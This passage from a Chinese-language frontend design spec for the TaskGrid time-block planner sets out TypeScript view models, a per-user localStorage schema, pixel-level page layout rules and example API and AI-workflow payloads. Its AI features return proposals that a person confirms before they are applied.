      'idSuffix', 'taskIdSuffix', 'ownerStrIdx', 'visIdx',
      'kindIdx', 'title', 'dayYmd', 'startTick', 'endTick', 'isLocked'
    ];
    rows: ReadonlyArray<readonly [
      string, string, number, number,
      number, string, number, number, number, 0 | 1
    ]>;
  };
}

export interface PhaseGridLinkBadgeVM {
  linkId: string;               // pgl_...
  connectionId: string;         // pgc_...
  remoteProjectId: string;
  remoteProjectName: string;    // 只读投影
  remoteTaskId: string;         // tsk_...（物理区别于本地 tki_...）
  remoteWbsBreadcrumb: string;  // 如 "二期交付 / 接口联调"（只读投影）
  remotePlanStartYmd: number | null;
  remotePlanEndYmd: number | null;
  remoteIsCritical: boolean;    // 关键路径高亮标记（只读投影）
  syncState:
    | 'active'
    | 'remote_summary_readonly'
    | 'remote_project_readonly'
    | 'remote_deleted'
    | 'conflict_pending'
    | 'auth_error';
  remoteDeepLinkUrl: string;
}

export interface TaskVM {
  id: string;                   // "tki_" + idSuffix (24 chars)
  workspaceId: string;          // wsp_...
  listId: string;               // lst_...
  visibility: Visibility;
  assigneeUserId: string | null;
  title: string;
  notesMd: string;
  blockedReason: string;
  status: TaskStatus;
  priority: TaskPriority;
  estimateMin: number;          // 0..14400，默认 30
  actualFocusMin: number;
  planDayYmd: number | null;
  progressPct: number;          // 0..100
  dueAtMs: number | null;       // dueDeltaSec !== null ? (baseEpochSec + dueDeltaSec) * 1000 : null
  sortKey: string;
  tags: string[];
  hasPhaseGridLink: boolean;    // (flagsMask & 1) !== 0
  remoteIsCritical: boolean;    // (flagsMask & 2) !== 0
  hasRecurrence: boolean;       // (flagsMask & 4) !== 0
  remoteReadonlyState: 'none' | 'remote_summary_readonly' | 'remote_project_readonly' | 'remote_deleted';
  checklistTotal: number;
  checklistDone: number;
  hlcStr: DecimalHlcStr;        // 十进制 64-bit HLC 水位字符串
  fieldHlcMap?: Partial<Record<TaskFieldShortKey, DecimalHlcStr>>;
  phasegridLink: PhaseGridLinkBadgeVM | null; // 按需展开任务详情时水合完整面包屑
}

export interface TimeblockVM {
  id: string;                   // "tbk_" + idSuffix
  workspaceId: string;
  ownerUserId: string;
  taskId: string | null;        // taskIdSuffix ? "tki_" + taskIdSuffix : null
  visibility: Visibility;
  blockKind: BlockKind;
  titleSnapshot: string;
  dayYmd: number;               // YYYYMMDD 整数，如 20261211
  startTick: number;            // 0..95（每刻度 = 15 分钟，36 = 09:00）
  endTick: number;              // 1..96（endTick > startTick）
  isLocked: boolean;
}

/** 视图 2 扁平化同高虚拟行模型：展开的检查项拆为独立 36px 子行，彻底根绝动态行高重叠 */
export type ListVirtualRow =
  | { kind: 'section_header'; key: string; heightPx: 36; listId: string; title: string; count: number }
  | { kind: 'task_row'; key: string; heightPx: 40; taskId: string; expanded: boolean }
  | { kind: 'checklist_subrow'; key: string; heightPx: 36; taskId: string; itemId: string }
  | { kind: 'checklist_add_row'; key: string; heightPx: 36; taskId: string };

export type DayBitmap96 = readonly [number, number, number];

export interface OfflineMutationEntry {
  idempotencyKey: string;
  entityType: 'task' | 'timeblock' | 'checklist';
  entityId: string;
  baseHlcStr: DecimalHlcStr;
  fieldPatches: Partial<Record<TaskFieldShortKey, unknown>>;
  fieldHlc: Partial<Record<TaskFieldShortKey, DecimalHlcStr>>;
}

export interface NormalizedWorkspaceStore {
  workspaceId: string;
  currentRole: WorkspaceRole;
  teamRev: number;
  lastServerHlc: DecimalHlcStr;
  clockOffsetMs: number;                            // 客户端与服务端物理时钟校准差值
  syncStatus: 'synced' | 'saving' | 'offline_dirty';
  dailyCapacityMin: number;                         // 默认 360 (6.0h)
  todayYmd: number;
  listsById: Record<string, {
    id: string;
    name: string;
    kind: ListKind;
    visibility: Visibility;
    colorHex: string;
    iconKey: string;
    sortKey: string;
    openCount: number;
  }>;
  tasksById: Record<string, TaskVM>;
  taskIdsByListId: Record<string, string[]>;
  expandedTaskIds: Record<string, boolean>;
  checklistsByTaskId: Record<string, Array<{
    id: string;
    title: string;
    isChecked: boolean;
    estimateMin: number;
    sortKey: string;
  }>>;
  timeblocksByDay: Record<number, TimeblockVM[]>;
  dayBitmapByDay: Record<number, DayBitmap96>;
  membersById: Record<string, {
    userId: string;
    displayName: string;
    emailDisplay: string;                           // 已通过 formatDisplayEmail 二次脱敏
    avatarInitial: string;
    role: WorkspaceRole;
  }>;
  undoTopHlcStr: DecimalHlcStr | null;              // 供 POST /history/undo 因果校验
  canUndo: boolean;
  canRedo: boolean;
  offlineQueue: OfflineMutationEntry[];
}
```

### 4.3 浏览器 `localStorage` 用户级命名空间隔离 Schema

严格执行《03》§5 与 `Tokeny UI 规范` 铁律 6：**同一浏览器切换不同 Tokeny 账号时绝不串数据**。所有本地存储键必须经 `userScopedKey(userId, suffix)` 构造为 `tkg:u:${userId}:${suffix}`（单机免登模式 `userId` 为固定保留值 `usr_00000000000000000000`）：

| 完整键名模板 | 数据类型与 JSON 结构 | 容量上限与淘汰策略 | 隐私与安全约束 |
| :--- | :--- | :--- | :--- |
| `tkg:u:${userId}:ws_prefs` | `{ lastWorkspaceId: string; wsNavTab: string; leftTreeCollapsed: boolean; privacyMaskOn: boolean }` | `< 512 B`；覆盖更新 | 仅存 UI 布尔与 `wsp_` ID。 |
| `tkg:u:${userId}:editor_view:${scopeId}` | `{ viewMode: EditorViewMode; slotHeightPx: 20 \| 28 \| 36; showCompleted: boolean; weekMode: boolean }` | 最多保留最近访问的 `20` 个 `scopeId`（超出按 `updatedAtMs` LRU 驱逐） | 保证每个空间/清单记住各自习惯视图。 |
| `tkg:u:${userId}:quick_draft:${scopeId}` | `{ text: string; updatedAtMs: number }` | 单条 `≤ 2,048` UTF-8 字节，最多 `10` 个草稿，超 `7 天` 自动清理；回车创建成功后立即 `removeItem` | **严禁跨 `userId` 读取**，防公共电脑下一位登录者看到上一位未发出的私密快录草稿。 |
| `tkg:u:${userId}:ai_prefs` | `{ panelOpen: boolean; preferredModelId: string }` | `< 256 B` | **严禁存入 `csrfToken`、API Key、SSO `code`、截图二进制或聊天记录**。 |
| `tkg:u:${userId}:focus_timer` | `{ focusId: string; taskId: string; targetEndMs: number; durationMin: number; pausedRemainSec: number \| null }` | `< 256 B`；计时结算或放弃后立即清除 | 页面 F5 刷新后 `< 5 ms` 无缝恢复倒计时读秒。 |

---

## 5. 接口与协议设计

### 5.1 Tokeny SaaS 像素级三页同构壳层 DOM 几何、真实 `.tk-*` 类层级与 `1280×720` 防溢出契约

#### 5.1.1 入口引入、品牌组件及常驻积分/用户胶囊完整 `.tk-*` 子类规范
1. **`web/src/main.tsx` 首行强制引入**：
   ```tsx
   import './tokeny-shell.css'; // 第 1 行锁死：原样加载 Tokeny v2.0 统一壳层样式，严禁增删改其中规则
   import './app.css';
   ```
2. **`TokenyLogoMark`**：严格使用官方 `T✦` `128×128` SVG 路径，内部 `<linearGradient>` ID 通过 `React.useId().replace(/[^a-zA-Z0-9_-]/g, '')` 动态隔离，杜绝同页多实例渲染时 SVG 渐变失效。
3. **`TokenyAppSwitcher`（九宫格生态切换器）**：
   - 挂载在三级页面最左第 1 槽位（`32×32px` `.tk-icon-btn` + `<LayoutGrid size={16} />`），点击展开 `280px` 圆角白底浮层；
   - 浮层头部：`TokenyLogoMark (20px)` + `Tokeny 云服务矩阵`；
   - 矩阵注册表（当前所在应用 **事格 TaskGrid** 高亮显示 `当前` 标签，其余新标签页打开）：
     1. **事格 TaskGrid** (`https://taskgrid.tokeny-ai.com`) — `时间块行动规划与团队分诊` 【**`当前`**】
     2. **序格 PhaseGrid** (`https://phasegrid.tokeny-ai.com`) — `智能项目排期与多维协同`
     3. **光格 LumaGrid** (`https://lumagrid.tokeny-ai.com`) — `AI 在线影像与无损修图`
     4. **墨格 InkGrid** (`https://inkgrid.tokeny-ai.com`) — `复杂报表与精准套打引擎`
     5. **绘界 DiagramForge** (`https://diagram.tokeny-ai.com`) — `AI 架构设计与协作白板`
     6. **简格 VitaGrid** (`https://vitagrid.tokeny-ai.com`) — `智能简历排版与精准投递`
   - 浮层底部固定链接：`Tokeny 统一账号与积分中心 ↗` (`https://tokeny-ai.com/membership`)。
4. **`<TokenyCreditsPill />` 与 `<TokenyUserMenu />` 真实 `.tk-*` 子类 DOM 树（锁死 `height: 32px`）**：
   ```tsx
   // TokenyCreditsPill.tsx — 工作台与操作台顶栏最右常驻，免登态显示 "--" 绝不隐藏跳动
   <div className="tk-credits-pill">
     <Coins size={14} color="#f59e0b" />
     <span className="tk-credits-label">积分</span>
     <span className="tk-credits-val">{formattedPoints}</span>
     <button type="button" className="tk-credits-refresh" onClick={refreshQuota} aria-label="刷新积分">
       <RefreshCw size={12} />
     </button>
     <span className="tk-credits-sep" />
     <a className="tk-credits-recharge" href={rechargeUrl} target="_blank" rel="noopener noreferrer">
       充值
     </a>
   </div>

   // TokenyUserMenu.tsx — 昵称强制 88px 省略截断，防长中文/英文名在 1280px 视口撑破顶栏
   <button type="button" className="tk-user-pill" onClick={toggleUserDropdown}>
     <span className="tk-user-avatar">{avatarInitial}</span>
     <span className="tkg-user-name" style={{ maxWidth: 88, overflow: 'hidden', textOverflow: 'ellipsis', whiteSpace: 'nowrap' }}>
       {displayName}
     </span>
     <ChevronDown size={13} />
   </button>
   ```

#### 5.1.2 页面一：`/` 宣传页 (`LandingPage`) 像素与零跑分黑话契约
- **吸顶顶栏 `.tk-lp-header`（锁死 `height: 64px`）→ 内部包裹 `.tk-lp-header-inner`（`max-width: 1280px`）**：
  - 左区 `.tk-lp-brand-group`：`TokenyAppSwitcher` → `.tk-v-sep` → `<a class="tk-lp-brand-link" href="/">`（内含 `TokenyLogoMark (28px)` + `<span class="tk-lp-brand-cn">事格</span>` + `<span class="tk-lp-brand-en">TaskGrid</span>`）→ `<span class="tk-lp-badge">Tokeny 云服务</span>`；
  - 中区 `.tk-lp-nav`：**一字不差锁死 3 个锚点**——`核心能力` (`#features`) · `行业模板` (`#templates`) · `生态服务` (`#ecosystem`)；
  - 右区 `.tk-lp-actions`：`了解积分权益` (`.tk-lp-btn-ghost` → `https://tokeny-ai.com/membership`) + `进入工作台` (`.tk-lp-btn-primary` → `/workspace`)。
- **首屏可交互双语快录 & `15m` 时间块动态预览 Hero（零跑分数字铁律）**：
  - 左侧清爽业务价值主张与双按钮（`立即进入工作台` → `/workspace`、`在线体验操作台` → `/editor`），**严禁在 Hero 角标、副标题或沙盘卡片上出现 `< 25 μs`、`< 1.2 ms`、`≤ 19 MiB`、`DFA`、`位图` 等任何底层性能跑分与技术名词**；
  - 右侧纯前端实时交互沙盘：预置可编辑快录输入框（示例口令：`明天上午10点 复盘大客户季度续约清单 ~45m !高优 #客户成功`），敲击实时展示日期/时长/优先级/标签彩色胶囊拆分，并同步映射至下方 `09:00–12:00` `15m` 时间块预览轴（含一条 `关联序格关键任务` 示例块）。
- **三大内容锚点区**：`#features`（4 大核心工作场景）· `#templates`（与 `D02` §4.3 同源的 16 套本土岗位 SOP 模板卡片，点击携带 `?tpl=tpl_00000000000000000003` 直入工作台启用）· `#ecosystem`（Tokeny 云服务矩阵协同区）。
- **深色 4 列矩阵大页脚 `.tk-lp-footer`（`#090d16`）→ `.tk-lp-footer-grid` → 4 × `.tk-lp-footer-col` + `.tk-lp-footer-bottom`**：
  - 第 1 列（`.tk-lp-footer-col`）：`TokenyLogoMark (28px)` + `Tokeny · 事格 TaskGrid` + 一句话云服务定位；
  - 第 2 列（`.tk-lp-footer-col` `<h4>产品导航</h4>`）：`进入工作台` (`/workspace`)、`在线操作台` (`/editor`)、`核心能力` (`#features`)、`行业模板` (`#templates`)；
  - 第 3 列（`.tk-lp-footer-col` `<h4>Tokeny 生态服务</h4>`）：`序格 PhaseGrid`、`光格 LumaGrid`、`墨格 InkGrid`、`绘界 DiagramForge`、`简格 VitaGrid` 官方域名链接；
  - 第 4 列（`.tk-lp-footer-col` `<h4>账号与积分</h4>`）：`Tokeny 官方网站` (`https://tokeny-ai.com`)、`会员与积分充值` (`https://tokeny-ai.com/membership`)、`统一单点登录` (`https://tokeny-ai.com/auth/sso`)；
  - 底部版权条 `.tk-lp-footer-bottom`：左 `© 2026 Tokeny AI. All rights reserved.` · 右 `Tokeny 统一 SaaS 服务体系`（**硬红线：`cloud` 模式下严禁在此处渲染 `Apache-2.0 (No-SaaS)` 开源协议冲突角标！**）。

#### 5.1.3 页面二：`/workspace` 工作台 (`WorkspacePage`，根容器 `.tk-ws-shell`，兼容 `/projects` 重定向) 像素契约
- **顶层双栏根容器 `.tk-ws-shell`（`100vw × 100vh, display: flex`）**：
  - **左侧导航栏 `.tk-ws-rail`（锁死 `width: 240px`）**：
    - 左上品牌头 `.tk-ws-rail-hdr`（锁死 `height: 56px`，**底边 `1px solid var(--tk-border)` 与右侧 `56px` `.tk-ws-topbar` 像素级完全齐平**）：`TokenyAppSwitcher` + 点击回 `/` 的 `TokenyLogoMark (24px)` + `事格 TaskGrid`；
    - 主新建区 `.tk-ws-rail-cta` → 全宽 `36px` `.tk-ws-create-btn`（`+ 新建行动空间 / 清单`）；
    - 导航菜单 `.tk-ws-nav`（5 项标准 `36px` `.tk-ws-nav-item`，激活态 `.active` 为 `#eef2ff` 底 + `#4338ca` 粗体）：
      1. `行动空间与清单`（默认首屏激活）
      2. `序格数据联通`（挂载共享组件 `<PhaseGridBridgePanel />`）
      3. `SOP 模板中心`（挂载共享组件 `<SopTemplateCatalogPanel />`）
      4. `日历订阅与密钥`（挂载共享组件 `<IcalAndApiKeyPanel />`）
      5. `已归档`
    - 左下底栏 `.tk-ws-rail-footer`（锁死 `height: 40px`）：左 `Tokeny 云服务` · 右 `<a href="/">产品首页</a>`（**严禁在左栏底部塞第二套用户卡片或技术参数徽章**）。
  - **右侧主舞台 `.tk-ws-main`**：
    - 顶栏 `.tk-ws-topbar`（锁死 `height: 56px`）：
      - 左 `.tk-ws-topbar-left`：`.tk-ws-topbar-title`（附 `overflow: hidden; text-overflow: ellipsis` 防长标题挤压）+ `.tk-ws-count-pill`；
      - 右 `.tk-ws-topbar-right`（**顺序锁死**）：`.tk-ws-search` (`220×32px`) → `<TokenyCreditsPill />` (`32px`) → `<TokenyUserMenu />` (`32px`)。
    - 首屏直达内容区（**反冗余铁律 3**）：仅保留单行 `36px` 轻量分组筛选条（`全部` / `个人私密 🔒` / `团队协作 👥` / `已关联序格`），第一屏直接展示用户的行动空间与常用清单卡片网格，严禁堆叠与左栏重复的大卡片墙。

#### 5.1.4 页面三：`/editor` 及 `/editor/:scopeId` 四视图操作台 (`EditorPage`) 像素与 `1280px` 紧凑预算契约
- **顶栏 `.tk-editor-topbar`（锁死 `height: 48px`，顶层裸露控件总数严格 `≤ 9` 个）**：
  - **左区 `.tk-editor-left`（严格按 1 → 5 排序）**：
    1. `TokenyAppSwitcher` (`32×32px`)
    2. **单一极简返回按钮 `.tk-back-ws-btn`**（`height: 32px`）：**内部只允许 `<ArrowLeft size={14} />` + `工作台` 三字**，点击跳 `/workspace`（严禁塞 Logo、斜杠或双返回按钮）
    3. `.tk-v-sep` (`1×16px`)
    4. 左清单树折叠按钮 `.tk-icon-btn` (`<PanelLeft size={16} />`)
    5. 单行可编辑标题 `.tk-doc-title-input`（宽屏 `max-width: 200px`；`< 1360px` 窄屏自动收紧 `max-width: 112px; text-overflow: ellipsis`）+ `.tk-status-dot`（绿 `#10b981` / 未同步 `.dirty` 琥珀 `#f59e0b`）。
  - **中区 `.tk-editor-center`**：
    1. 撤销 / 重做：两个 `32×32px` `.tk-icon-btn`（`<Undo2 size={15} />` / `<Redo2 size={15} />`）；
    2. 四视图分段切换胶囊 `.tk-seg-group` (`32px`)，含 4 个 `.tk-seg-btn` (`26px`)：
       - 视口 `>= 1360px` 标准文案：`今日时间块` | `清单与分诊` | `四象限矩阵` | `看板流`
       - 视口 `< 1360px`（含 `1280×720`）自动切换紧凑文案：**`时间块` | `清单` | `四象限` | `看板`**（使中区总宽从 `398px` 降至 `308px`，确保整条 `48px` 顶栏在 `1280px` 视口下总内容宽 **`1180px ≤ 1190px`**，零挤压零换行！）。
  - **右区 `.tk-editor-right`（严格按 1 → 5 排序，零彩虹按钮）**：
    1. **`工具` 下拉菜单 (`.tk-btn-outline`)**：`<SlidersHorizontal size={14} />` + **`工具`** + `<ChevronDown size={13} />` —— 收纳 7 项低频入口，点击弹窗在 `.tk-modal-backdrop > .tk-modal-card > .tk-modal-hdr` 内**直接挂载与 `/workspace` 100% 同源的 `panels/*` 业务组件（反冗余铁律 4）**：
       - `序格同步与工时草稿推送`（挂载 `<PhaseGridBridgePanel />`）
       - `群聊与截图智能分诊`（展开右侧 `.tk-ai-panel` 并切换至群聊榨汁输入模式）
       - `套用 SOP 行动模板`（挂载 `<SopTemplateCatalogPanel />`）
       - `CSV / 日程 (.ics) 批量导入`
       - `日历订阅 (.ics) 设置`（挂载 `<IcalAndApiKeyPanel tab="ical" />`）
       - `API 与外部助手密钥`（挂载 `<IcalAndApiKeyPanel tab="apikeys" />`）
       - `空间成员与离职交接`（挂载 `<WorkspaceGovernancePanel />`）
    2. **`导出` 按钮 (`.tk-btn-outline`)**：`<Download size={14} />` + **`导出`**（下拉触发 `D04` 端点：`每日时间块行动手账 (PDF)`、`团队周执行报告 (PDF)`、`导出当前任务 (CSV)`、`导出日程文件 (.ics)`）。
    3. **`AI 助手` 按钮 (`.tk-ai-trigger-btn`)**：`<Sparkles size={14} />` + **`AI 助手`**（文案锁死 `AI 助手`；当存在未审阅 `pending` 提案且面板收起时，仅在按钮内文字旁点缀 `6×6px` 提示圆点，绝不增加顶栏外部控件数）。
    4. `.tk-v-sep` (`1×16px`)
    5. **`<TokenyCreditsPill />` (`32px`) + `<TokenyUserMenu />` (`32px`)**。
- **右侧无遮罩停靠式 AI 面板 `.tk-ai-panel`（锁死 `width: 380px`）**：
  - `44px` `.tk-ai-hdr`：左 **`.tk-ai-hdr-left`**（内含 `.tk-ai-hdr-icon` (`Sparkles`) + `.tk-ai-hdr-title` **`Tokeny AI 助手`** + `.tk-ai-hdr-tag` **`行动规划`**）；右 `清空` + `关闭 ×`；
  - `36px` `.tk-ai-modelbar`：左 `模型` + `<select class="tk-ai-model-select">`；右 `🪙 积分 {points|--}`；遇 HTTP `402` 或 `cloud` 积分 `<= 0` 时紧贴下方展开琥珀色充值引导卡（指向 `https://tokeny-ai.com/membership` + `已充值，刷新积分` 按钮）；
  - `.tk-ai-body`：顶部 4 个 `.tk-ai-chip` 快捷指令胶囊（一一对应 `D06` 4 大流式工作流：`📋 粘贴群聊/截图拆待办` → `chaos-extract`、`🗓️ 智能排满今日时间块` → `auto-timebox`、`🧩 拆解当前任务微步骤` → `micro-breakdown`、`📝 生成今日日报与工时草稿` → `eod-reconcile`）+ 对话流 + 内嵌 `Dry-Run` 提案确认卡；
  - `.tk-ai-input-wrap`：支持最多 `3` 张 `≤ 4 MiB` 截图粘贴预览 + `.tk-ai-inputbox` + `.tk-ai-textarea` + `.tk-ai-send-btn`。
- **底部状态栏 `.tk-editor-footer`（锁死 `height: 28px`）**：
  - 左区 `.tk-editor-footer-left`（带 `min-width: 0; overflow: hidden; text-overflow: ellipsis; white-space: nowrap` 单行截断保护）：同步圆点 + `Tokeny 云服务就绪` + `|` + `今日已排 4.5h / 6.0h · 待完成 8 项`；
  - 右区 `.tk-editor-footer-right`（`flex-shrink: 0`）：时间网格缩放 `- 100% +` + `|` + `快捷键 ?` + `Tokeny · 事格`。

#### 5.1.5 统一 SSO 登录门禁 (`SsoLoginGate`) 与统一弹窗壳层 (`.tk-modal-*`) 像素契约
1. **`SsoLoginGate`（`cloud` 模式未登录拦截页）**：
   - 浅灰亮色画布底 `var(--tk-bg-canvas)` (`#f8fafc`) 垂直水平居中一张 `max-width: 440px; width: 100%` 白底卡片（`border-radius: 16px`, `border: 1px solid var(--tk-border)`, `box-shadow: var(--tk-shadow-lg)`, `padding: 32px`）；
   - 卡片顶部：`TokenyLogoMark (32px)` + `事格 TaskGrid` + `.tk-lp-badge` (`Tokeny 云服务`)；
   - 标题：`登录事格工作台`（`20px bold #0f172a`），副标题 + 3 条清爽零黑话用户权益列表：
     - `✓ 自然语言快录与 15 分钟时间块日程，跨设备实时同步`
     - `✓ 个人私密空间独立保护，团队公共分诊清晰透明`
     - `✓ 与序格 PhaseGrid 项目排期无缝互通，共享 Tokeny 通用积分`
   - 主行动按钮：`height: 44px; width: 100%; border-radius: 10px; background: var(--tk-brand-gradient); color: #fff; font-weight: 600` —— **`使用 Tokeny 账号一键登录`**（点击跳 `/api/v1/auth/sso/login?next=${encodeURIComponent(validatedSafeNext)}`）；
   - 卡片底部：返回 `产品首页` (`/`) 与 `了解 Tokeny 云服务矩阵` 轻量链接。
2. **统一弹窗壳层（严禁自造彩色渐变弹窗头或臆造 `tokeny-shell.css` 之外的非标 `.tk-modal-*` 子类）**：
   - 所有弹窗严格采用 `tokeny-shell.css` 定义的三层标准类名：`<div className="tk-modal-backdrop"><div className="tk-modal-card"><div className="tk-modal-hdr">...</div><div className="tkg-modal-section">...</div></div></div>`（头部恒为纯白 `#ffffff` + `1px solid var(--tk-border)` 底线）。

### 5.2 前后端通信协议载荷契约（100% 逐字节对齐 `D01 / D02 / D03 / D04 / D06`）

#### 5.2.1 启动自举与 CSRF 令牌协议 `GET /api/v1/auth/bootstrap`（对齐 `D01` §5.1.1）
```json
{
  "ok": true,
  "requestId": "req_91a4f02c8b3e1107",
  "data": {
    "mode": "cloud",
    "ssoEnabled": true,
    "ssoProviderName": "Tokeny",
    "localAuthEnabled": false,
    "managedAiOnly": true,
    "csrfToken": "c7f29e8a11044b9d83a71e02f95c4d12",
    "user": {
      "id": "usr_01jex8k9m2p4q6r8s0t2",
      "tenantId": "tnt_01jex8k9k0a2b4c6d8e0",
      "displayName": "林致远",
      "displayAccount": "138****5678",
      "emailDisplay": "Tokeny 统一账号",
      "avatarUrl": null,
      "authSource": "tokeny_sso",
      "tokenyConnected": true,
      "tokenyKeyLast4": "9f2a",
      "rechargeUrl": "https://tokeny-ai.com/membership"
    },
    "workspaces": [
      {
        "id": "wsp_01jex8k9n8v0w2x4y6z8",
        "slug": "personal",
        "name": "我的行动空间",
        "kind": "personal",
        "role": "owner",
        "timezone": "Asia/Shanghai",
        "dailyCapacityMin": 360,
        "workdayStartTick": 36,
        "workdayEndTick": 72,
        "rev": 42,
        "isDefault": true
      }
    ]
  }
}
```
> **CSRF 与双重脱敏契约**：① `apiClient.ts` 将 `data.csrfToken` 存入模块私有内存变量，对一切 `POST / PUT / PATCH / DELETE` 请求自动注入请求头 `X-CSRF-Token: <csrfToken>`；② 服务端已过滤合成邮箱仅下发 `emailDisplay: "Tokeny 统一账号"`，前端渲染层仍统一经过 `formatDisplayEmail(user.emailDisplay)` 二次兜底。

#### 5.2.2 字符串驻留列式快照解包协议 `GET /api/v1/workspaces/{workspaceId}/snapshot?weekYmd=20261207`（对齐 `D04` §5.1.2）
```json
{
  "ok": true,
  "requestId": "req_4f92a81c00d37b11",
  "data": {
    "schemaVer": 1,
    "workspaceId": "wsp_01jex8k9n8v0w2x4y6z8",
    "teamRev": 1048,
    "serverHlc": "11796950819204",
    "baseEpochSec": 1796688000,
    "dailyCapacityMin": 360,
    "todayYmd": 20261211,
    "enums": {
      "status": ["triage", "todo", "doing", "blocked", "done", "cancelled"],
      "priority": ["p0", "p1", "p2", "p3"],
      "visibility": ["private", "team"],
      "blockKind": ["task_exec", "fixed_event", "focus_buffer"]
    },
    "strings": [
      "",
      "lst_01jex8k9p2a4b6c8d0e2",
      "lst_01jex900t1b3v5w7x9y1",
      "usr_01jex8k9m2p4q6r8s0t2"
    ],
    "lists": [
      { "id": "lst_01jex8k9p2a4b6c8d0e2", "name": "个人收集箱", "kind": "inbox", "visibility": "private", "colorHex": "#6366F1", "iconKey": "inbox", "sortKey": "00" },
      { "id": "lst_01jex900t1b3v5w7x9y1", "name": "客户交付行动流", "kind": "team", "visibility": "team", "colorHex": "#4F46E5", "iconKey": "users", "sortKey": "10" }
    ],
    "members": [
      { "userId": "usr_01jex8k9m2p4q6r8s0t2", "displayName": "林致远", "emailDisplay": "Tokeny 统一账号", "avatarUrl": null, "role": "owner" }
    ],
    "tasks": {
      "columns": ["idSuffix", "title", "statusIdx", "prioIdx", "visIdx", "listStrIdx", "assigneeStrIdx", "estMin", "dueDeltaSec", "progPct", "chkTotal", "chkDone", "flagsMask", "hlcStr"],
      "rows": [
        ["01jexa77k9m2n4p6q8r0", "交付网关压测报告", 2, 0, 1, 2, 3, 120, 313200, 50, 4, 2, 3, "11796950819100"],
        ["01jexb88m3n5p7q9r1s3", "个人年度体检复查", 1, 1, 0, 1, 3, 60, 302400, 0, 0, 0, 0, "11796950819204"]
      ]
    },
    "timeblocks": {
      "columns": ["idSuffix", "taskIdSuffix", "ownerStrIdx", "visIdx", "kindIdx", "title", "dayYmd", "startTick", "endTick", "isLocked"],
      "rows": [
        ["01jexc11m3n5p7q9r1s3", "01jexa77k9m2n4p6q8r0", 3, 1, 0, "交付网关压测报告", 20261211, 38, 46, 0],
        ["01jexc22k4m6n8p0q2r4", "01jexb88m3n5p7q9r1s3", 3, 0, 0, "个人年度体检复查", 20261211, 56, 60, 1]
      ]
    }
  }
}
```

#### 5.2.3 `15m` 时间块拖拽改期（`PATCH`）与待排池拖入新建（`POST`）协议（对齐 `D03` §5.1.1）
1. **已有时间块平移/跨日移动/上下拉伸**：`PATCH /api/v1/workspaces/{workspaceId}/timeblocks/{blockId}`
   - 请求头：`X-CSRF-Token` + `X-Idempotency-Key: ui-tbk-01jexc11m3-1797042012`
   - 请求体（`clientHlc` 为十进制 64-bit 整数字符串）：
     ```json
     {
       "dayYmd": 20261212,
       "startTick": 56,
       "endTick": 60,
       "clientHlc": "11796950851002"
     }
     ```
2. **左侧待排池任务拖入时间轴新建执行块**：`POST /api/v1/workspaces/{workspaceId}/timeblocks`
   - 请求体：
     ```json
     {
       "taskId": "tki_01jexa77k9m2n4p6q8r0",
       "blockKind": "task_exec",
       "dayYmd": 20261211,
       "startTick": 40,
       "endTick": 44,
       "clientHlc": "11796950862001"
     }
     ```

#### 5.2.4 实时积分查询与 4 大 AI 工作流 SSE 协议（对齐 `D06` §4.3 & §5.1–§5.3）
- **实时积分与模型查询**：`GET /api/v1/ai/quota?workspaceId=${workspaceId}`（返回 `credits.availablePoints`、`credits.rechargeUrl` 与 `models[]`）。
- **4 大独立行动 AI 流式端点**（请求头均带 `Accept: text/event-stream` 与 `X-CSRF-Token`）：
  1. `POST /api/v1/workspaces/{workspaceId}/ai/chaos-extract`（群聊文本 JSON 或含 `1..3` 张 `≤ 4 MiB` 截图的 `multipart/form-data`）
  2. `POST /api/v1/workspaces/{workspaceId}/ai/auto-timebox`
  3. `POST /api/v1/workspaces/{workspaceId}/ai/micro-breakdown`
  4. `POST /api/v1/workspaces/{workspaceId}/ai/eod-reconcile`
- **SSE `402` 错误帧**：
  ```text
  event: error
  data: {"code":"TKG_AI_INSUFFICIENT_CREDITS","message":"Tokeny 积分余额不足，充值后可继续使用群聊智能分诊与自动排块","retryable":false,"details":{"reason":"UPSTREAM_402_INSUFFICIENT_BALANCE","rechargeUrl":"https://tokeny-ai.com/membership","currentPoints":0}}
  ```
- **SSE `event: proposal` 标准提案帧（逐字节对齐 `D06` `ProposedActionItem`）**：
  ```text
  event: proposal
  data: {"proposalId":"prp_01jexd55x2y3z4a5b6c7","kind":"chaos_extract","status":"pending","summaryTitle":"从群聊记录识别出 2 项行动任务（含 1 项关联序格关键任务）","proposalPayload":{"sourceKind":"multimodal_vision","imageCount":1,"ignoredChatterCount":5,"items":[{"itemIndex":0,"actionType":"create_task","title":"周四前补充华东合同盖章扫描件","targetListId":"lst_01jex900t1b3v5w7x9y1","visibility":"team","priority":"p0","estimateMin":30,"dueAtMs":1797066000000,"assigneeUserId":"usr_01jex8k9m2p4q6r8s0t2","matchedPhaseGridLinkId":"pgl_01j9z1b2c3d4e5f6g7h8","confidence":0.95}]}}
  ```
- **人类会话核销与拒绝**：
  - 确认应用：`POST /api/v1/workspaces/{workspaceId}/ai/proposals/{proposalId}/apply`（请求体 `{"selectedIndices":[0],"itemOverrides":{},"pushTimesheetToPhaseGrid":false}`）；
  - 放弃提案：`POST /api/v1/workspaces/{workspaceId}/ai/proposals/{proposalId}/reject`。

#### 5.2.5 因果安全撤销/重做、离线合并与私密公开专用协议（对齐 `D02` & `D04`）
1. **撤销与重做**：
   - `POST /api/v1/workspaces/{workspaceId}/history/undo`（请求体 `{"expectedForwardHlcStr": "11796950862001"}`）
   - `POST /api/v1/workspaces/{workspaceId}/history/redo`
2. **弱网/离线恢复批量三路合并**：
   - `POST /api/v1/workspaces/{workspaceId}/sync/mutations`（提交 `OfflineMutationEntry[]`，含 11 短键十进制 `fieldHlc`；若返回 `422 TKG_COLLAB_HLC_DRIFT_EXCEEDED`，读取 `details.serverTimeMs` 更新 `store.clockOffsetMs` 后重算客户端 HLC 重试 1 次）。
3. **个人私密任务显式公开至团队清单**：
   - `POST /api/v1/workspaces/{workspaceId}/tasks/{taskId}/publish-to-team`（请求体 `{"targetListId": "lst_01jex900t1b3v5w7x9y1", "targetStatus": "todo"}`，强制浏览器 `user_session` + `X-CSRF-Token`）。

#### 5.2.6 全局快捷键与右键上下文菜单矩阵

| 快捷键 / 交互触发 | 作用域 | 执行动作 | 冲突保护规则 |
| :--- | :--- | :--- | :--- |
| `Ctrl/Cmd + K` | `/workspace` & `/editor` | 唤起居中极速跳转与全局搜索面板 | 自动屏蔽浏览器默认地址栏聚焦 |
| `N` | `/editor` 非输入态 | 光标立即聚焦顶部双语快录输入框 | 焦点在 `input/textarea/[contenteditable]` 内不触发 |
